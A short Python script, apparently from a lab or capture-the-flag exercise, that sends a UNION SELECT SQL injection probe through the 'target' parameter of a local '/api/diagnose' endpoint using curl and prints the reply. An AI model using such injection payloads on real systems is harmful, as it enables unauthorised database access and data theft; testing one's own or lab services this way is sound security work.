import subprocess
import urllib.parse

# Test with 1 column UNION SELECT - string literal
target = f"localhost' UNION SELECT 'test'--"
encoded_target = urllib.parse.quote(target, safe='')
url = f"http://127.0.0.1:26786/api/diagnose?target={encoded_target}"
result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
print(result.stdout)

